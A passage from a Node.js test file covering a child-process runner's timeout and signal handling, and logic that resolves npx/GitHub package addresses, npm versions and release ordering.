  assert.deepEqual(await runProgram(process.execPath, ["-e", child], { timeout: 700 }), { ok: false, text: "" }); // It has no code, because it did not end by itself.
  assert.ok(Date.now() - start < 3000);
  assert.deepEqual(await runProgram(process.execPath, ["-e", "console.log('ok')"], { timeout: 20_000 }), { ok: true, code: 0, text: "ok\n" });
});

test("a program that stays after the first signal, as npm does, ends a moment later", { skip: isWindows && "Windows ends it at once" }, async () => {
  const file = join(root, "stays.txt");
  const stays = 'process.once("SIGTERM", () => {}); require("fs").writeFileSync(process.argv[1], String(process.pid)); setInterval(() => {}, 1000);';
  assert.equal((await runProgram(process.execPath, ["-e", stays, file], { timeout: 2500 })).ok, false);
  const pid = Number(readFileSync(file, "utf8")), lives = () => { try { return process.kill(pid, 0); } catch { return false; } };
  for (const end = Date.now() + 5000; lives() && Date.now() < end;) await delay(50);
  assert.equal(lives(), false);
});

test("an own entry starts the version that npx took from GitHub, if the npm of the person can do that", () => {
  const folder = join(root, "npx", "node_modules");
  mkdirSync(join(folder, "runthrough"), { recursive: true });
  const commit = "a".repeat(40);
  writeFileSync(join(folder, ".package-lock.json"), JSON.stringify({ packages: { "node_modules/runthrough": { resolved: `git+ssh://git@github.com/jamesyshd19-cmyk/runthrough.git#${commit}` } } }));
  const running = packageAddress(join(folder, "runthrough")), agent = (npm) => `${npm} node/v24.9.0 linux x64 workspaces/false`;
  assert.equal(running, `${address}#${commit}`);
  assert.equal(packageAddress(), address);
  for (const npm of ["npm/11.0.0", "npm/12.2.3"]) assert.deepEqual([ownAddress(agent(npm), running), needsNewerNpm(running, agent(npm))], [running, false], npm);
  assert.deepEqual([ownAddress(agent("npm/10.9.9"), running), needsNewerNpm(running, agent("npm/10.9.9"))], [address, true]);
  for (const other of ["pnpm/11.1.0", "yarn/1.22.0"]) assert.deepEqual([ownAddress(agent(other), running), needsNewerNpm(running, agent(other))], [address, false], other);
  assert.equal(ownAddress(agent("npm/11.0.0"), address), address); // A ZIP has no request or commit.
  assert.match(connectWords("codex", running).join(" "), /npx --prefer-offline --allow-git=root -y /);
  assert.doesNotMatch(connectWords("codex", RELEASE).join(" "), /prefer-offline/); // Without the word, a new start sees if the release is still the same.
  const order = ["v0.4.0", "v0.5.0-alpha.2", "v0.5.0-alpha.10", "v0.5.0-beta.1", "v0.5.0", "v0.10.0-alpha.1"].map((version) => `${address}#${version}`);
  for (const [index, one] of order.entries()) for (const [second, two] of order.entries()) assert.equal(isNewer(one, two), index > second, `${one} ${two}`);
  for (const two of [address, running]) assert.equal(isNewer(order[0], two) || isNewer(two, order[0]), false); // A commit has no order.
});
